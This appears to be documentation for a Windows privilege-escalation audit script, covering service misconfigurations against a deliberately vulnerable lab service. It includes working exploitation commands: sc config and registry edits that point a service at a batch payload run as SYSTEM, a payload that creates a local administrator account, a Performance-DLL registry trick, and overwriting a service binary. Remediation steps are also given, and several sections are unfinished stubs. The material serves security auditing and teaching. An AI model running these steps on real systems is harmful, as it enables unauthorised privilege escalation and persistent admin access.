# Services

## SCM Permissions

### Description

In Windows, the Service Control Manager (SCM) is _a Remote Procedure Call (RPC) server_ that provides an interface for managing services on a Windows machine either locally or remotely (e.g.: maintain the database of installed services, start/stop services, enumerate services, etc.). Special permissions can be configured on services to allow low privilege users to manipulate them through the SCM. Although access rights such as `SERVICE_START` (i.e. "start a service"), can usually be given without any worry, other ones such as `SERVICE_CHANGE_CONFIG` (i.e. "change the configuration of a service") may have unintended consequences and allow a low privilege user to execute arbitrary code as SYSTEM.

### Script Output

```console
+------+------------------------------------------------+------+
| TEST | SERVICES > SCM Permissions                     | VULN |
+------+------------------------------------------------+------+
| DESC | Interact with the Service Control Manager (SCM) and   |
|      | check whether the current user can modify any         |
|      | registered service.                                   |
+------+-------------------------------------------------------+
[*] Found 1 result(s).

Name           : DVWS
ImagePath      : C:\DVWS\Vuln Service\service.exe
User           : LocalSystem
Status         : Stopped
UserCanStart   : True
UserCanRestart : True
```

### Exploitation

According to the output of the script:  

☑️ the configuration of the `DVWS` service can be modified by the current user;  
☑️ the `DVWS` service can be started by the current user;  
☑️ the `DVWS` service can be restarted (i.e. it can be started and stopped) by the current user.

Exploit steps:

1. __Copy a malicious executable__ to the machine (e.g.: `C:\Temp\evil.exe`) or __create a BATCH file__ (e.g.: `C:\Temp\payload.bat`)
2. __Stop the service__
3. __Change the "binary path name"__ (and the start name if necessary)
4. __Start the service__
5. __Cleanup__

Stop the service
```console
C:\Temp>net stop DVWS
The Damn Vulnerable Windows Service service is stopping..
The Damn Vulnerable Windows Service service was stopped successfully.
```

Modify the configuration
```console
C:\Temp>sc config DVWS binpath= "C:\Windows\system32\cmd.exe /C C:\Temp\payload.bat"
[SC] ChangeServiceConfig SUCCESS

C:\Temp>sc config DVWS obj= "LocalSystem"
[SC] ChangeServiceConfig SUCCESS
```

Payload file sample
```batch
@echo off
REM Create the user "hacker" and add it the local admin group
net user hacker SuperP@ss123 /ADD
net localgroup Administrators hacker /ADD
```

ℹ️ There does not seem to be any easy way to modify the configuration of a service with PowerShell. Using WMI, you will likely get an "Access denied" error because WMI is a COM interface and, as such, implements additional access checks. The most reliable way to do this in PowerShell would be to call Win32 functions using P/Invoke.

Start the service
```console
c:\Temp>net start DVWS
The service is not responding to the control function.

More help is available by typing NET HELPMSG 2186.
```

ℹ️ If you get the error code `2186`, this is perfectly fine. It means `The service is not responding to the control function`. Service binaries are supposed to implement special functions that the SCM uses to control it (e.g.: start/stop). Here we replaced the target binary with `cmd.exe`, which does not implement these control functions, hence the error.

Cleanup
```console
C:\Temp>sc config DVWS binpath= "C:\DVWS\Vuln Service\service.exe"
[SC] ChangeServiceConfig SUCCESS

C:\Temp>sc config DVWS obj= "NT AUTHORITY\LocalService" password= ""
[SC] ChangeServiceConfig SUCCESS

C:\Temp>net start DVWS
The Damn Vulnerable Windows Service service is starting.
The Damn Vulnerable Windows Service service was started successfully.
```

### Remediation

1. Open the Microsoft Management Console (MMC).
2. Add the "Security Templates" snap-in.
3. Under the "Templates" node, create a new template (Right-click > "New Template...")
4. Expand the "System Services" node and double-click the vulnerable service.
5. Click "Edit Security..." and, in the window, review the permissions.
6. Click OK to close all the windows and save the template (Template node > right-click > Save).
7. Add the "Security Configuration and Analysis" snap-in".
8. Right-click and the snap-in and "Open Database".
9. Import the template that has just been created.
10. Right-click the snap-in and "Analyze Computer Now". A red cross should be displayed on the service name. This means that the current configuration does not match the new configuration.
11. Apply the new configuration by right-clicking the snap-in and selecting "Configure Computer Now" in the menu.

## Registry Permissions

### Description

In Windows, the configuration of each installed service is saved in the registry under the key `HKLM\SYSTEM\CurrentControlSet\Services`. For example, if the name of a given service is `SomeService`, a registry key with the same name is created: `HKLM\SYSTEM\CurrentControlSet\Services\SomeService`, and is populated with some mandatory sub-keys and values. Since registry keys are securable objects, fine-grained access rights can be configured (in a similar way to file system folders for example). This means that low privilege users could be granted special permissions that are not present by default. Such permissions would allow low privilege users to alter the configuration of an existing service and therefore escalate their privileges.

### Script Output

```console
+------+------------------------------------------------+------+
| TEST | SERVICES > Registry Permissions                | VULN |
+------+------------------------------------------------+------+
| DESC | Parse the registry and check whether the current user |
|      | can modify the configuration of any registered        |
|      | service.                                              |
+------+-------------------------------------------------------+
[+] Found 1 result(s).

Name              : DVWS
ImagePath         : C:\DVWS\Vuln Service\service.exe
User              : LocalSystem
ModifiablePath    : {Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\DVWS}
IdentityReference : NT AUTHORITY\Authenticated Users
Permissions       : {ReadControl, ReadData/ListDirectory, AppendData/AddSubdirectory, WriteData/AddFile...}
Status            : Stopped
UserCanStart      : True
UserCanRestart    : True
```

### Exploitation

According to the output of the script:

☑️ the configuration of the `DVWS` service can be modified by the current user directly in the registry;  
☑️ the `DVWS` service can be started by the current user;  
☑️ the `DVWS` service can be restarted (i.e. it can be started and stopped) by the current user.  

__Scenario #1__ - The current user has `WriteData/AddFile` rights

1. __Copy a malicious executable__ to the machine (e.g.: `C:\Temp\evil.exe`) or __create a BATCH file__ (e.g.: `C:\Temp\payload.bat`)
2. __Stop the service__
3. __Modify the configuration__ of the service (`ImagePath` and `ObjectName` if necessary)
4. __Start the service__
5. __Cleanup__

Stop the service
```console
C:\Temp>net stop DVWS
The Damn Vulnerable Windows Service service is stopping..
The Damn Vulnerable Windows Service service was stopped successfully.
```

Modify the configuration
```console
C:\Temp>reg ADD HKLM\SYSTEM\CurrentControlSet\Services\DVWS /v ImagePath /d "C:\Windows\System32\cmd.exe /C C:\Temp\payload.bat" /f
The operation completed successfully.

C:\Temp>reg ADD HKLM\SYSTEM\CurrentControlSet\Services\DVWS /v ObjectName /d "LocalSystem" /f
The operation completed successfully.
```

Start the service
```console
C:\Temp>net start DVWS
The service is not responding to the control function.

More help is available by typing NET HELPMSG 2186.
```

ℹ️ If you get the error code `2186`, this is perfectly fine. It means `The service is not responding to the control function`. Service binaries are supposed to implement special functions that the SCM uses to control it (e.g.: start/stop). Here we replaced the target binary with `cmd.exe`, which does not implement these control functions, hence the error.

Cleanup
```console
C:\Temp>reg ADD HKLM\SYSTEM\CurrentControlSet\Services\DVWS /v ImagePath /d "C:\DVWS\Vuln Service\service.exe" /f
The operation completed successfully.

C:\Temp>reg ADD HKLM\SYSTEM\CurrentControlSet\Services\DVWS /v ObjectName /d "NT AUTHORITY\LocalService" /f
The operation completed successfully.

C:\Temp>net start DVWS
The Damn Vulnerable Windows Service service is starting.
The Damn Vulnerable Windows Service service was started successfully.
```

__Scenario #2__ - The current user has `AppendData/AddSubdirectory` rights

1. __Create a Windows Performance DLL__ and copy it to the machine
2. __Create a Performance sub-key__ and populate it with the appropriate values
3. __Trigger the actualization of the Windows Performance Counters__ to force the WMI service to load the DLL as SYSTEM
4. __Cleanup__

Create a `Performance` sub-key and populate it
```powershell
$ServiceKey = "SYSTEM\CurrentControlSet\Services\DVWS\Performance"
[Microsoft.Win32.Registry]::LocalMachine.CreateSubKey($ServiceKey)
New-ItemProperty -Path "HKLM:$($ServiceKey)" -Name Library -Value "C:\Temp\winperf.dll" -PropertyType String -Force | Out-Null
New-ItemProperty -Path "HKLM:$($ServiceKey)" -Name Open -Value "OpenPerfData" -PropertyType String -Force | Out-Null
New-ItemProperty -Path "HKLM:$($ServiceKey)" -Name Collect -Value "CollectPerfData" -PropertyType String -Force | Out-Null
New-ItemProperty -Path "HKLM:$($ServiceKey)" -Name Close -Value "ClosePerfData" -PropertyType String -Force | Out-Null
```

⚠️ The names that are set in the `Open`, `Collect` and `Close` values must match the name of the functions that are exported in the DLL.

Trigger the actualization of the Windows Performance Counters
```powershell
Get-WmiObject -List | Where-Object { $_.Name -Like "Win32_Perf*" }
```

Cleanup
```powershell
[Microsoft.Win32.Registry]::LocalMachine.DeleteSubKey($ServiceKey)
```

### Remediation

1. Open the registry editor as an administrator
2. Go to the vulnerable service node under `HKLM\SYSTEM\CurrentControlSet\Services`
3. Right-click and select "Permissions..." in the menu
4. Review the ACL and remove any unnecessary permission that would have been granted to low privilege users

## Binary Permissions

### Description

:construction: TODO :construction:

### Script Output

```console
+------+------------------------------------------------+------+
| TEST | SERVICES > Binary Permissions                  | VULN |
+------+------------------------------------------------+------+
| DESC | List all services and check whether the current user  |
|      | can modify the target executable or write files in    |
|      | its parent folder.                                    |
+------+-------------------------------------------------------+
[*] Found 1 result(s).

Name              : DVWS
ImagePath         : C:\DVWS\Vuln Service\service.exe
User              : LocalSystem
ModifiablePath    : C:\DVWS\Vuln Service\service.exe
IdentityReference : NT AUTHORITY\Authenticated Users
Permissions       : {Delete, WriteAttributes, Synchronize, ReadControl...}
Status            : Stopped
UserCanStart      : True
UserCanRestart    : True
```

### Exploitation

According to the output of the script:

☑️ the executable used by the DVWS service can be modified by the current user;  
☑️ the DVWS service can be started by the current user;  
☑️ the DVWS service can be restarted (i.e. it can be started and stopped) by the current user.  

Manual verification:

* From a command prompt

```console
C:\Temp>icacls "C:\DVWS\Vuln Service\service.exe"
C:\DVWS\Vuln Service\service.exe BUILTIN\Administrators:(I)(F)
                                 NT AUTHORITY\SYSTEM:(I)(F)
                                 BUILTIN\Users:(I)(RX)
                                 NT AUTHORITY\Authenticated Users:(I)(M)

Successfully processed 1 files; Failed processing 0 files
```

* With PowerShell

```console
PS C:\Temp> (Get-Acl "C:\DVWS\Vuln Service\service.exe").AccessToString
BUILTIN\Administrators Allow  FullControl
NT AUTHORITY\SYSTEM Allow  FullControl
BUILTIN\Users Allow  ReadAndExecute, Synchronize
NT AUTHORITY\Authenticated Users Allow  Modify, Synchronize
```

Exploit steps:

1. Copy a malicious executable to the machine (e.g.: C:\Temp\evil.exe)
2. Create a backup of the existing executable
3. Stop the service
4. Replace the content of the existing executable
5. Start and Stop the service
6. Cleanup

⚠️ If the vulnerable service is started and you cannot stop it, you will not be able to overwrite the target executable because, as long as a process uses this binary, a `HANDLE` will remain open on the file. However, the service might still be exploitable, depending on the permissions of the folder.

Create a backup of the existing executable
```console
C:\Temp>copy "C:\DVWS\Vuln Service\service.exe" .
        1 file(s) copied.
```

Stop the service
```console
C:\Temp>net stop DVWS
The Damn Vulnerable Windows Service service is stopping..
The Damn Vulnerable Windows Service service was stopped successfully.
```

Replace the content of the existing executable
```console
C:\Temp>copy /Y evil.exe "C:\DVWS\Vuln Service\service.exe"
        1 file(s) copied.
```

ℹ️ You can just `copy` your file and overwrite the existing one (`/Y` suppresses the confirmation prompt). The original permissions of the file will be preserved. In PowerShell, you can use `Copy-Item evil.exe "C:\DVWS\Vuln Service\service.exe" -Force`.

```console
C:\Temp>net start DVWS
The service is not responding to the control function.

More help is available by typing NET HELPMSG 2186.
```

Cleanup
```console
C:\Temp>copy /Y service.exe "C:\DVWS\Vuln Service\service.exe"
        1 file(s) copied.

C:\Temp>net start DVWS
The Damn Vulnerable Windows Service service is starting.
The Damn Vulnerable Windows Service service was started successfully.
```

### Remediation

:construction: TODO :construction:

## Unquoted Path

### Description

:construction: TODO :construction:

### Script Output

```console
+------+------------------------------------------------+------+
| TEST | SERVICES > Unquoted Path                       | VULN |
+------+------------------------------------------------+------+
| DESC | List registered services and check whether any of     |
|      | them is configured with an unquoted path that can be  |
|      | exploited.                                            |
+------+-------------------------------------------------------+
[*] Found 1 result(s).

Name              : DVWS
ImagePath         : C:\DVWS\Vuln Service\service.exe
User              : LocalSystem
ModifiablePath    : C:\DVWS
IdentityReference : NT AUTHORITY\Authenticated Users
Permissions       : {Delete, WriteAttributes, Synchronize, ReadControl...}
Status            : Stopped
UserCanStart      : True
UserCanRestart    : True
```

### Exploitation

:construction: TODO :construction:

### Remediation

:construction: TODO :construction:
